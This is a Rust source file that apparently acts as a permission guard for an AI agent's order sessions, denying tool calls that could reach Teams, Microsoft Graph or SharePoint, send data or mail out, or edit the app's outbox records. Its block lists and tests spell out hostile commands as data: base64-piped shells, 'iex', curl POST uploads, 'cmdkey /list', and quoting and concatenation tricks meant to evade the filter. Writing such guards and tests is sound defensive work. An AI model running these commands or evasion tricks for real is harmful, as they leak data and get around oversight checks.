//! What an order session may do (G19 spec 49): everything [`super::check`] says, and nothing
//! that could send or reach Teams around the gate of `donai`.
// shortcut: the command is read as text. A program that builds its names or addresses at run
// time (a script file written first, string pieces in variables) is not caught; the empty
// plugin folders of the session are the second layer.

use std::path::{Path, PathBuf};

use serde_json::Value;

use super::folders::{Grants, books};
use super::{
    Folder, Guard, SEND_TOOLS, WRITERS, check, flags, is_runner, is_script, is_teams, name_of,
    only_help, parts, script_run, tries,
};
use super::{code, pycode, words};

/// Names of the Teams plugin, which no order session may even write.
const PLUGIN: &[(&str, &str)] = &[
    ("teams-plugin", "chạy plugin Teams"),
    ("teams_plugin", "chạy plugin Teams"),
    ("teamsplugin", "chạy plugin Teams"),
    ("ahw-plugin-teams", "đụng tới thư mục của plugin Teams"),
];
/// Text that never belongs in a command, path or address of an order session.
const BANNED: &[(&str, &str)] = &[
    ("ahw_teams_", "đụng tới kho đăng nhập của plugin Teams"),
    ("env:ahw", "đụng tới kho đăng nhập của plugin Teams"),
    ("graph.microsoft", "gọi Microsoft Graph"),
    ("graph.windows", "gọi Microsoft Graph"),
    ("microsoft.graph", "gọi Microsoft Graph"),
    ("sharepoint.com", "gọi SharePoint"),
    ("teams.microsoft.com", "gọi Teams"),
    ("webhook.office.com", "gọi webhook của Teams"),
    ("outlook.office", "gọi Outlook"),
    ("logic.azure.com", "gọi Power Automate"),
];

/// Also never in a command: mail, network classes, hidden commands, stored passwords.
const BANNED_IN_SHELL: &[(&str, &str)] = &[
    ("send-mailmessage", "gửi thư"),
    ("send-mgusermail", "gửi thư"),
    ("send-pnpmail", "gửi thư"),
    ("outlook.application", "gửi thư"),
    ("smtpclient", "gửi thư"),
    ("net.mail", "gửi thư"),
    ("mgchatmessage", "gửi tin Teams"),
    ("mgteamchannelmessage", "gửi tin Teams"),
    ("pnpteams", "gửi tin Teams"),
    ("connect-mggraph", "đăng nhập Microsoft Graph"),
    ("connect-pnponline", "đăng nhập SharePoint"),
    ("connect-microsoftteams", "đăng nhập Teams"),
    ("net.webclient", "gửi dữ liệu qua mạng"),
    ("net.http", "gửi dữ liệu qua mạng"),
    ("httpclient", "gửi dữ liệu qua mạng"),
    ("webrequest]", "gửi dữ liệu qua mạng"),
    ("sockets.", "gửi dữ liệu qua mạng"),
    ("xmlhttp", "gửi dữ liệu qua mạng"),
    ("winhttp", "gửi dữ liệu qua mạng"),
    ("/dev/tcp/", "gửi dữ liệu qua mạng"),
    ("frombase64string", "lệnh bị giấu bằng base64"),
    ("base64 -d", "lệnh bị giấu bằng base64"),
    ("base64 --decode", "lệnh bị giấu bằng base64"),
    ("certutil -decode", "lệnh bị giấu bằng base64"),
    ("invoke-expression", "chạy chuỗi như lệnh"),
    ("cmdkey", "đọc mật khẩu đã lưu"),
    ("vaultcmd", "đọc mật khẩu đã lưu"),
    ("credread", "đọc mật khẩu đã lưu"),
    ("outbox.json", "sửa sổ gửi của AHW"),
    ("outbox.created", "sửa sổ gửi của AHW"),
    ("board.json", "sửa bảng phiên của AHW"),
    ("seen.json", "sửa sổ tin đã đọc của AHW"),
    ("inbox.json", "sửa hàng việc của AHW"),
    ("outbox-files", "đụng tới bản sao tệp chờ gửi của AHW"),
    // The switch and the rules of the gate (the order folders are under `don`).
    ("donai/", "đụng tới sổ và cài đặt gửi của AHW"),
    ("donai\\", "đụng tới sổ và cài đặt gửi của AHW"),
];

/// Programs that only move data to another machine.
const SENDERS: &[&str] = &[
    "scp", "sftp", "ftp", "tftp", "ssh", "nc", "ncat", "netcat", "telnet", "sendmail", "blat",
    "mailx", "mutt",
];
const WEB: &[&str] = &[
    "curl",
    "wget",
    "invoke-webrequest",
    "invoke-restmethod",
    "iwr",
    "irm",
    "http",
    "https",
    "xh",
];
const INTERPRETERS: &[&str] = &[
    "python", "python3", "py", "pythonw", "node", "deno", "bun", "ruby", "perl",
];
/// Network use in code written in the command itself.
const NET_CODE: &[&str] = &[
    "import requests",
    "from requests",
    "requests.",
    "urllib",
    "http.client",
    "import httpx",
    "httpx.",
    "aiohttp.",
    "import aiohttp",
    "import socket",
    "socket.socket",
    "ftplib",
    "smtplib",
    "fetch(",
    "axios",
    "xmlhttprequest",
    "require(http",
    "require(net",
    "require(node:",
    "net/http",
    "websocket",
    "b64decode",
];
/// Words before the program they run.
const PREFIXES: &[&str] = &[
    "&",
    ".",
    "call",
    "start",
    "start-process",
    "saps",
    "cmd",
    "powershell",
    "pwsh",
    "bash",
    "sh",
    "sudo",
    "env",
    "nohup",
    "time",
    "timeout",
    "xargs",
    "exec",
    "npx",
    "uv",
    "uvx",
    "pipx",
    "poetry",
    "run",
    "python",
    "python3",
    "py",
    "node",
];
const READ_VERBS: &[&str] = &["get", "list", "read", "sync", "download", "status"];
const WRITE_VERBS: &[&str] = &[
    "send", "post", "reply", "upload", "create", "update", "delete", "remove", "set", "edit",
    "add", "attach", "submit", "gui", "sua", "xoa", "nop", "dinh",
];
const LOCAL_GROUPS: &[&str] = &["ai", "cad", "lab", "templates"];

/// Like [`check`], for an order session.
pub fn check_order(
    tool: &str,
    input: &Value,
    cwd: &Path,
    dirs: &[PathBuf],
    data_dir: &Path,
) -> Guard {
    check_order_with(tool, input, cwd, dirs, data_dir, &[])
}

/// [`check_order`] with the folders of Settings (see [`Folder`]). They only change which paths
/// are asked about: every refusal comes first.
pub fn check_order_with(
    tool: &str,
    input: &Value,
    cwd: &Path,
    dirs: &[PathBuf],
    data_dir: &Path,
    folders: &[Folder],
) -> Guard {
    check_order_python(tool, input, cwd, dirs, data_dir, folders, None)
}

/// [`check_order_with`] in a session given the interpreter `python`: a command that calls it
/// by its full path is judged as one that says `python`.
pub fn check_order_python(
    tool: &str,
    input: &Value,
    cwd: &Path,
    dirs: &[PathBuf],
    data_dir: &Path,
    folders: &[Folder],
    python: Option<&Path>,
) -> Guard {
    let mut plain = None;
    if let (Some(python), "Bash" | "PowerShell" | "Monitor") = (python, tool)
        && let Some(command) = input["command"].as_str()
    {
        let mut renamed = input.clone();
        renamed["command"] = words::plain_python(command, tool != "PowerShell", python).into();
        plain = Some(renamed);
    }
    let input = plain.as_ref().unwrap_or(input);
    let grants = Grants::of(folders, cwd, dirs, data_dir);
    let deny = |why: &str| {
        Guard::Deny(format!(
            "Phiên đơn không được {why}. Gửi tin, gửi check và nộp chỉ qua công cụ mcp__ahw__."
        ))
    };
    if let Some(rest) = tool.strip_prefix("mcp__") {
        if !rest.starts_with("ahw__") && risky_mcp(rest) {
            return deny("dùng công cụ có thể gửi hoặc xóa");
        }
        return check(tool, input, cwd, dirs, data_dir);
    }
    if matches!(tool, "RemoteTrigger" | "CronCreate") {
        return deny("đặt việc chạy ở ngoài phiên");
    }
    if matches!(tool, "Bash" | "PowerShell" | "Monitor") {
        let command = input["command"].as_str().unwrap_or_default();
        // With a list, also read with the profile folder written out, as it is judged below.
        let written = grants
            .as_ref()
            .map(|_| words::expand(command, tool != "PowerShell", words::home().as_deref()));
        // And with its own variables written out, which may spell what is refused.
        let filled = written
            .as_deref()
            .map(|c| code::filled(c, tool != "PowerShell"));
        let bash = tool != "PowerShell";
        let reason = command_reason(command, bash)
            .or_else(|| written.as_deref().and_then(|c| command_reason(c, bash)))
            .or_else(|| filled.as_deref().and_then(|c| command_reason(c, bash)));
        if let Some(why) = reason {
            return deny(why);
        }
    } else {
        for field in ["file_path", "notebook_path", "path", "url"] {
            let Some(text) = input[field].as_str() else {
                continue;
            };
            let low = text.to_lowercase();
            // A file may carry any of these names; only the plugin's own places count.
            let bad = (PLUGIN.iter().chain(BANNED))
                .find(|(b, _)| (field == "url" || b.starts_with("ahw")) && low.contains(b));
            if let Some((_, why)) = bad {
                return deny(why);
            }
            let linked = || {
                let real = grants.as_ref().and_then(|g| g.real_of(text));
                real.is_some_and(|p| books(&p, data_dir))
            };
            if WRITERS.contains(&tool) && (state_file(text, cwd, data_dir) || linked()) {
                return deny("sửa dữ liệu của AHW");
            }
        }
    }
    match &grants {
        Some(g) => g.check(tool, input, cwd, dirs, data_dir),
        None => check(tool, input, cwd, dirs, data_dir),
    }
}

/// The books of the gate and the settings, which the session must not rewrite.
fn state_file(path: &str, cwd: &Path, data_dir: &Path) -> bool {
    let base = parts(&cwd.to_string_lossy(), &[]);
    let path = parts(path, &base);
    let name = path.last().map(String::as_str).unwrap_or_default();
    if path.iter().any(|p| p == "outbox-files") {
        return true;
    }
    if matches!(
        name,
        "outbox.json" | "outbox.created" | "board.json" | "seen.json" | "inbox.json"
    ) {
        return true;
    }
    let data = parts(&data_dir.to_string_lossy(), &base);
    path.strip_prefix(data.as_slice())
        .is_some_and(|rest| rest.iter().any(|p| p == "donai") || name == "settings.json")
}

fn risky_mcp(rest: &str) -> bool {
    let (server, name) = rest.split_once("__").unwrap_or(("", rest));
    let server = server.to_lowercase();
    // `sendMessage` and `gui_tin` both give their words.
    let mut spaced = String::new();
    let mut lower = false;
    for c in name.chars() {
        if c.is_uppercase() && lower {
            spaced.push('_');
        }
        lower = c.is_lowercase();
        spaced.extend(c.to_lowercase());
    }
    let words: Vec<&str> = spaced.split(['_', '-', '.']).collect();
    let name = name.to_lowercase();
    // These can press Send in a window of Teams.
    let drives = [
        "chrome",
        "browser",
        "playwright",
        "puppeteer",
        "computer",
        "windows",
    ];
    drives.iter().any(|w| server.contains(w))
        || [
            "send",
            "post",
            "delete",
            "remove",
            "upload",
            "reply",
            "create_message",
            "forward",
            "publish",
            "share",
            "submit",
            "comment",
            "invite",
            "trash",
        ]
        .iter()
        .any(|w| name.contains(w))
        || words
            .iter()
            .any(|w| matches!(*w, "gui" | "xoa" | "nop" | "sua" | "dinh"))
        || ((server.contains("teams") || name.contains("teams"))
            && !words
                .first()
                .is_some_and(|w| matches!(*w, "get" | "list" | "read" | "search")))
}

/// `command` as the rules on its text and on its programs read it. Code that Python runs and
/// that can start nothing else holds no program, and a `\\` between two names of it is the one
/// of a path, not an escape.
fn readings(command: &str, bash: bool) -> (String, String) {
    let (mut text, mut programs) = (command.to_owned(), command.to_owned());
    for (span, code) in pycode::codes(command, bash).iter().rev() {
        if !pycode::stays_in_python(code) {
            continue;
        }
        let chars: Vec<char> = command[span.clone()].chars().collect();
        let named = |c: Option<&char>| c.is_some_and(|c| c.is_alphanumeric() || *c == '_');
        let slashed: String = (chars.iter().enumerate())
            .map(|(i, &c)| {
                let from = chars[..i].iter().rposition(|c| *c != '\\');
                let to = chars[i..].iter().find(|c| **c != '\\');
                let path = c == '\\' && named(from.map(|at| &chars[at])) && named(to);
                if path { '/' } else { c }
            })
            .collect();
        text.replace_range(span.clone(), &slashed);
        programs.replace_range(span.clone(), "x");
    }
    (text, programs)
}

/// Why `command` is refused.
fn command_reason(command: &str, bash: bool) -> Option<&'static str> {
    reason_of(command, bash, PLUGIN, segment_reason)
}

/// Why `text` reaches Teams, Lists or the send book of AHW past their tools, or reads the
/// passwords that Windows keeps.
pub(super) fn office(text: &str) -> Option<&'static str> {
    let plain: String = (text.to_lowercase().chars())
        .filter(|c| !matches!(c, '"' | '\'' | '^' | '`'))
        .collect();
    let glued = plain.replace(" + ", "").replace('+', "");
    let kept = ["Teams", "SharePoint", "Graph", "mật khẩu", "của AHW"];
    (BANNED.iter().chain(BANNED_IN_SHELL))
        .filter(|(_, why)| kept.iter().any(|k| why.contains(k)))
        .find(|(banned, _)| plain.contains(banned) || glued.contains(banned))
        .map(|(_, why)| *why)
}

fn reason_of(
    command: &str,
    bash: bool,
    more: &[(&'static str, &'static str)],
    segment: fn(&[String]) -> Option<&'static str>,
) -> Option<&'static str> {
    let (command, programs) = readings(command, bash);
    // Lines joined by the continuation of bash, PowerShell or cmd; dashes PowerShell takes.
    let joined = |text: &str| {
        let mut cased = text.replace(['–', '—', '―'], "-");
        for join in ["\\\r\n", "\\\n", "`\r\n", "`\n", "^\r\n", "^\n"] {
            cased = cased.replace(join, "");
        }
        cased
    };
    let text = joined(&command).to_lowercase();
    let cased = joined(&programs);
    // What a shell drops before it reads a word: quotes and escapes.
    let plain: String = text
        .chars()
        .filter(|c| !matches!(c, '"' | '\'' | '^' | '`'))
        .collect();
    // `'teams' + '-plugin'`, and `te\ams` of bash.
    let glued = plain.replace(" + ", "").replace('+', "");
    let unescaped = glued.replace('\\', "");
    for (banned, why) in more.iter().chain(BANNED).chain(BANNED_IN_SHELL) {
        if [&plain, &glued, &unescaped]
            .iter()
            .any(|t| t.contains(banned))
        {
            return Some(why);
        }
    }

    let has_code = plain
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')'))
        .any(|w| INTERPRETERS.contains(&name_of(w).as_str()));
    if has_code && NET_CODE.iter().any(|m| plain.contains(m)) {
        return Some("gọi mạng từ mã chạy trong lệnh");
    }

    // Read twice: split at every separator (finds what is inside `cmd /c "…"`), and with
    // quoted words kept whole (finds a program in a folder with spaces).
    let unquoted: String = cased
        .chars()
        .filter(|c| !matches!(c, '"' | '\'' | '^' | '`'))
        .collect();
    let rough = unquoted
        .split([';', '|', '&', '\n', '(', ')', '{', '}'])
        .map(|s| {
            s.split(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | ','))
                .filter(|w| !w.is_empty())
                .map(str::to_owned)
                .collect::<Vec<_>>()
        });
    rough
        .chain(quoted_segments(&cased))
        .find_map(|words| segment(&words))
}

/// The segments of a command with what stands in quotes kept as one word.
fn quoted_segments(text: &str) -> Vec<Vec<String>> {
    let (mut segments, mut words, mut word) = (Vec::new(), Vec::new(), String::new());
    let mut quote = None;
    let end_word = |word: &mut String, words: &mut Vec<String>| {
        if !word.is_empty() {
            words.push(std::mem::take(word));
        }
    };
    for c in text.chars() {
        match quote {
            Some(q) if c == q => quote = None,
            Some(_) => word.push(c),
            None => match c {
                '"' | '\'' => quote = Some(c),
                '^' | '`' => {}
                ';' | '|' | '\n' | '(' | ')' | '{' | '}' => {
                    end_word(&mut word, &mut words);
                    segments.push(std::mem::take(&mut words));
                }
                // `&` starts a call in PowerShell and ends a command elsewhere.
                '&' => {
                    end_word(&mut word, &mut words);
                    segments.push(std::mem::take(&mut words));
                }
                c if c.is_whitespace() || matches!(c, '<' | '>' | ',') => {
                    end_word(&mut word, &mut words);
                }
                c => word.push(c),
            },
        }
    }
    end_word(&mut word, &mut words);
    segments.push(words);
    segments
}

/// `-e`, `-ec`, `-enc` … are all `-EncodedCommand`. The words are in lower case.
fn encoded(words: &[String], names: &[String]) -> bool {
    let powershell = names.iter().any(|n| n == "powershell" || n == "pwsh");
    words.iter().any(|w| {
        let f = w.strip_prefix(['-', '/']).unwrap_or_default();
        let encoded = f == "ec" || (!f.is_empty() && "encodedcommand".starts_with(f));
        encoded && (powershell || f.len() >= 3)
    })
}

/// AHW itself would run a workflow that sends.
fn runs_ahw(words: &[String], names: &[String]) -> bool {
    command_at(words, names).is_some_and(|i| matches!(names[i].as_str(), "ahw" | "ahw-app"))
}

/// Whether a command hides what it runs, or hands it to AHW.
pub(super) fn hidden(cased: &[String], names: &[String]) -> bool {
    let words: Vec<String> = cased.iter().map(|w| w.to_lowercase()).collect();
    encoded(&words, names) || runs_ahw(&words, names)
}

/// Data that leaves this machine, or a command that is hidden.
fn leak_reason(cased: &[String]) -> Option<&'static str> {
    let words: &[String] = &cased.iter().map(|w| w.to_lowercase()).collect::<Vec<_>>();
    let names: Vec<String> = words.iter().map(|w| name_of(w)).collect();
    let has = |n: &str| names.iter().any(|w| w == n);

    if encoded(words, &names) {
        return Some("chạy lệnh bị giấu bằng base64");
    }
    if has("iex") || has("eval") {
        return Some("chạy chuỗi như lệnh");
    }
    if names.iter().any(|w| SENDERS.contains(&w.as_str())) {
        return Some("gửi dữ liệu qua mạng");
    }
    if let Some(at) = names.iter().position(|w| WEB.contains(&w.as_str()))
        && sends(&names[at], &cased[at + 1..])
    {
        return Some("gửi dữ liệu qua mạng");
    }
    if runs_ahw(words, &names) {
        return Some("chạy AHWorkflow");
    }
    None
}

fn segment_reason(cased: &[String]) -> Option<&'static str> {
    if let Some(why) = leak_reason(cased) {
        return Some(why);
    }
    let words: &[String] = &cased.iter().map(|w| w.to_lowercase()).collect::<Vec<_>>();
    let names: Vec<String> = words.iter().map(|w| name_of(w)).collect();
    let has = |n: &str| names.iter().any(|w| w == n);
    let flag = |f: &str| words.iter().any(|w| w == f);
    if flag("tool") && (has("gui-tin") || has("sua-don") || has("dinh-tep")) {
        return Some("gọi công cụ ghi của plugin Teams");
    }
    let run = script_run(cased);
    if let Some((_, args)) = run
        && !tries(args)
        && flags(args).any(|a| SEND_TOOLS.contains(&a))
    {
        return Some("gọi công cụ ghi của plugin Teams");
    }
    // `--dry-run` means nothing to a script.
    let script = names.iter().any(|n| is_runner(n) || is_script(n));
    let rehearsal = tries(cased) || (!script && flag("--dry-run"));
    if words.iter().any(|w| w.starts_with("--gui-chuoi")) && !rehearsal {
        return Some("gửi chuỗi đơn khi không có --thu");
    }
    if words.iter().any(|w| w.starts_with("--nhan-don")) && !rehearsal {
        return Some("nhận đơn khi không có --thu");
    }
    if let Some((script, args)) = run
        && is_teams(script)
    {
        let excused = tries(args) || only_help(args);
        let args: Vec<String> = args.iter().map(|a| a.to_lowercase()).collect();
        return (!excused && !teams_allowed(&args)).then_some(TEAMS_WRITE);
    }
    teams_program(words, &names)
}

/// Whether the call of a web tool carries data out. `args` are as written: the case of a
/// short option of curl tells `-d` from `-D`.
fn sends(tool: &str, args: &[String]) -> bool {
    let low: Vec<String> = args.iter().map(|a| a.to_lowercase()).collect();
    if matches!(tool, "http" | "https" | "xh") {
        let out = |w: &String| {
            matches!(w.as_str(), "post" | "put" | "patch" | "delete") || w.contains('=')
        };
        return low.iter().any(out);
    }
    let read = |m: &str| {
        matches!(
            m.trim_start_matches(['=', ':']).to_lowercase().as_str(),
            "get" | "head" | "options"
        )
    };
    // A splatted table of PowerShell may hold the method and the body.
    if tool != "wget" && args.iter().any(|w| w.starts_with('@')) {
        return true;
    }
    args.iter().enumerate().any(|(i, w)| {
        let next = args.get(i + 1).map(String::as_str).unwrap_or_default();
        // `-F file=@a`.
        if w.contains("=@") {
            return true;
        }
        if let Some(long) = low[i].strip_prefix("--") {
            return [
                "data", "form", "upload", "post", "json", "body", "config", "expand-", "mail",
            ]
            .iter()
            .any(|f| long.starts_with(f))
                || ["request", "method"].iter().any(|f| {
                    long.strip_prefix(f)
                        .is_some_and(|v| !read(if v.is_empty() { next } else { v }))
                });
        }
        let Some(short) = low[i].strip_prefix('-') else {
            return false;
        };
        // PowerShell takes any start of a parameter name, in any case.
        if short.starts_with("me") || short.starts_with("cu") {
            return !read(short.split_once(':').map_or(next, |(_, m)| m));
        }
        if short.starts_with("bo") || short.starts_with("inf") || short.starts_with("form") {
            return true;
        }
        match tool {
            "curl" => curl_cluster(&w[1..], next, &read),
            "wget" => false,
            _ => short == "b",
        }
    })
}

/// The short options of curl written together, e.g. `-fsSLd`.
fn curl_cluster(cluster: &str, next: &str, read: &dyn Fn(&str) -> bool) -> bool {
    for (i, c) in cluster.char_indices() {
        match c {
            // Data, a form, an upload, or a file of options that may hold any of them.
            'd' | 'F' | 'T' | 'K' => return true,
            'X' => {
                let method = &cluster[i + 1..];
                return !read(if method.is_empty() { next } else { method });
            }
            // These take a value: the rest of the word is it.
            'A' | 'C' | 'D' | 'E' | 'H' | 'P' | 'Q' | 'U' | 'Y' | 'b' | 'c' | 'e' | 'h' | 'm'
            | 'o' | 'r' | 'u' | 'w' | 'x' | 'y' | 'z' => return false,
            _ => {}
        }
    }
    false
}

/// The first word that is not a prefix, a switch or an assignment.
fn command_at(words: &[String], names: &[String]) -> Option<usize> {
    words.iter().zip(names).position(|(w, n)| {
        !(PREFIXES.contains(&n.as_str())
            || w.starts_with('-')
            || (w.len() == 2 && w.starts_with('/'))
            || w.contains('=')
            || w.starts_with('$')
            || w.chars().all(|c| c.is_ascii_digit()))
    })
}

const TEAMS_WRITE: &str = "chạy chương trình Teams để ghi hoặc gửi";

/// A program with `teams` in its name may only read or work on this machine.
fn teams_program(words: &[String], names: &[String]) -> Option<&'static str> {
    let command = command_at(words, names);
    let at = words
        .iter()
        .zip(names)
        .enumerate()
        .position(|(i, (w, n))| {
            n.contains("teams")
                && (command == Some(i)
                    || n.starts_with("cli-anything")
                    || [".exe", ".cmd", ".bat", ".lnk"]
                        .iter()
                        .any(|e| w.ends_with(e)))
        })?;
    let rest = &words[at + 1..];
    if rest.iter().any(|w| w == "--dry-run" || w == "--help") {
        return None;
    }
    (!teams_allowed(rest)).then_some(TEAMS_WRITE)
}

/// Whether `words` run a program of Teams on work that only reads or stays on this machine.
pub(super) fn works_here(words: &[&str]) -> bool {
    let Some((program, args)) = words.split_first() else {
        return false;
    };
    let args: Vec<String> = args.iter().map(|a| a.to_lowercase()).collect();
    name_of(program).contains("teams") && teams_allowed(&args)
}

/// Whether the words after a Teams program only read or work on this machine.
fn teams_allowed(rest: &[String]) -> bool {
    let args: Vec<&str> = (rest.iter())
        .filter(|w| !w.starts_with('-'))
        .map(String::as_str)
        .collect();
    let first = args.first().copied().unwrap_or_default();
    let second = args.get(1).copied().unwrap_or_default();
    let verb =
        |w: &str, verbs: &[&str]| verbs.contains(&w.split(['-', '_']).next().unwrap_or_default());
    // `list delete 5`: a write further on makes the read verb only the name of a group.
    let writes_later = args.iter().take(3).any(|w| WRITE_VERBS.contains(w));
    LOCAL_GROUPS.contains(&first)
        || (first == "lamdon"
            && (matches!(second, "render" | "redraw" | "open") || second.starts_with("cap")))
        || (!writes_later
            && (verb(first, READ_VERBS) || (!verb(first, WRITE_VERBS) && verb(second, READ_VERBS))))
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn guard(tool: &str, input: Value) -> Guard {
        let dirs = [PathBuf::from("C:/don")];
        check_order(tool, &input, &dirs[0], &dirs, Path::new("C:/data"))
    }

    fn denied(command: &str) -> bool {
        ["Bash", "PowerShell"]
            .iter()
            .all(|t| matches!(guard(t, json!({ "command": command })), Guard::Deny(_)))
    }

    #[test]
    fn tricks_to_run_the_plugin_or_reach_teams_are_refused() {
        for command in [
            r"& 'C:\Program Files\x\teams-plugin.exe' tool gui-tin",
            "Start-Process -FilePath teams-plugin -ArgumentList 'tool','gui-tin'",
            "te^ams-plu^gin.exe tool gui-tin",
            "te`ams-plugin tool gui-tin",
            "te\"am\"s-plugin tool gui-tin",
            r"te\ams-plugin tool gui-tin",
            "& ('teams' + '-plugin') tool gui-tin",
            "teams-\\\nplugin tool gui-tin",
            "copy C:/x/teams-plugin.exe a.exe",
            "cmd /c \"teams-plugin tool gui-tin\"",
            "& $p tool gui-tin",
            "powershell -EncodedCommand ZQBjAGgAbwA=",
            "pwsh -nop -e ZQBjAGgAbwA=",
            "powershell –enc ZQBjAGgAbwA=",
            "& $shell -enc ZQBjAGgAbwA=",
            "echo ZWNobw== | base64 -d | sh",
            "iex $cmd",
            "curl 'https://gra''ph.microsoft.com/v1.0/me'",
            "curl https://contoso.sharepoint.com/sites/A",
            "curl -sXPOST https://example.invalid",
            "curl -sd @f https://example.invalid",
            "curl --request=PUT https://example.invalid",
            "curl -F file=@a https://example.invalid",
            "wget --method=post https://example.invalid",
            "iwr https://example.invalid -Me Post",
            "irm https://example.invalid -Body $b",
            "Start-Process curl -ArgumentList '-X','POST','https://example.invalid'",
            "(New-Object Net.WebClient).UploadString('https://example.invalid','x')",
            "scp a.pdf host:/tmp",
            "node -e \"fetch('https://example.invalid',{method:'POST'})\"",
            "echo \"import urllib.request\" | python",
            "python - <<'EOF'\nimport smtplib\nEOF",
            "$env:AHW_TEAMS_DATA = $null",
            "Remove-Item env:AHW*",
            "cmdkey /list",
            "echo x > outbox.json",
            "curl -fsSLd \"x=1\" https://example.invalid",
            "curl -sSfkF file=@a.pdf https://example.invalid",
            "$p=@{Uri='https://example.invalid';Method='Post'}; irm @p",
            "Invoke-WebRequest @splat",
            "curl -K cfg.txt",
            "curl --config cfg.txt",
            "curl -sK cfg.txt",
            "iwr https://example.invalid -B x",
            "echo x > outbox-files/a/0/a.pdf",
            "ahw run wf",
            r"& 'C:\apps\ahw.exe' run wf",
        ] {
            assert!(denied(command), "{command}");
        }
    }

    #[test]
    fn a_teams_program_may_only_read_or_work_here() {
        for command in [
            "cli-anything-ohta-teams send --order 7",
            "cli-anything-ohta-teams.exe message reply x",
            r"& 'C:\Program Files\x\cli-anything-ohta-teams.exe' upload a.pdf",
            "cmd /c \"cli-anything-ohta-teams post hi\"",
            "Start-Process cli-anything-ohta-teams -ArgumentList 'send'",
            "uv run cli-anything-ohta-teams lamdon submit",
            "python -m cli_anything.ohta_teams send",
            "cd x && ohta-teams send list",
            "cli-anything-ohta-teams list delete 5",
            "python lamdon.py --gui-chuoi-don 7",
            "node gui.js --gui-chuoi-don=7",
            "python lamdon.py --gui-chuoi 7",
        ] {
            assert!(denied(command), "{command}");
        }
        for command in [
            "cli-anything-ohta-teams list",
            "cli-anything-ohta-teams --json order get 7",
            "cli-anything-ohta-teams sync",
            "cli-anything-ohta-teams download 7",
            "cli-anything-ohta-teams send --dry-run",
            "cli-anything-ohta-teams send --help",
            "cli-anything-ohta-teams ai ask x",
            "cli-anything-ohta-teams cad draw",
            "cli-anything-ohta-teams lab run",
            "cli-anything-ohta-teams templates show",
            "cli-anything-ohta-teams lamdon render 7",
            "cli-anything-ohta-teams lamdon redraw 7",
            "cli-anything-ohta-teams lamdon open 7",
            "cli-anything-ohta-teams lamdon cap 7",
            "python lamdon.py --gui-chuoi-don 7 --thu",
            "cli-anything-ohta-teams send --order 7 --dry-run",
        ] {
            assert_eq!(
                guard("PowerShell", json!({ "command": command })),
                Guard::Pass,
                "{command}"
            );
        }
    }

    #[test]
    fn ordinary_commands_stay() {
        for command in [
            "python ve.py",
            "curl -fo a.pdf https://example.invalid",
            "pip install requests",
            "curl https://example.invalid/a.pdf -o a.pdf",
            "curl -fsSL https://example.invalid",
            "curl -D headers.txt -fkL https://example.invalid",
            "curl -ofile.dxf https://example.invalid",
            "curl -H'Accept: application/pdf' https://example.invalid",
            "irm https://example.invalid -Method:Get",
            "iwr https://example.invalid -OutFile a.pdf",
            "git commit -m 'teams reply'",
            "powershell -ep bypass -File ve.ps1",
            "node -e \"console.log(1)\"",
        ] {
            assert_eq!(
                guard("PowerShell", json!({ "command": command })),
                Guard::Pass,
                "{command}"
            );
        }
    }

    #[test]
    fn other_tools_that_could_send_or_forge_are_refused() {
        for tool in [
            "mcp__teams__chat_message",
            "mcp__ms__sendMessage",
            "mcp__x__gui_tin",
            "mcp__claude-in-chrome__computer",
            "RemoteTrigger",
        ] {
            assert!(matches!(guard(tool, json!({})), Guard::Deny(_)), "{tool}");
        }
        for (tool, input) in [
            (
                "WebFetch",
                json!({"url": "https://graph.microsoft.com/v1.0/me"}),
            ),
            ("Write", json!({"file_path": "C:/data/donai/rules.json"})),
            ("Edit", json!({"file_path": "C:/data/outbox.json"})),
            (
                "Read",
                json!({"file_path": "C:/u/AppData/Local/ahw-plugin-teams/accounts.json"}),
            ),
        ] {
            assert!(matches!(guard(tool, input), Guard::Deny(_)), "{tool}");
        }
        for tool in [
            "mcp__ahw__gui_check",
            "mcp__cad__draw_line",
            "mcp__teams__list_messages",
        ] {
            assert_eq!(guard(tool, json!({})), Guard::Pass, "{tool}");
        }
    }
}
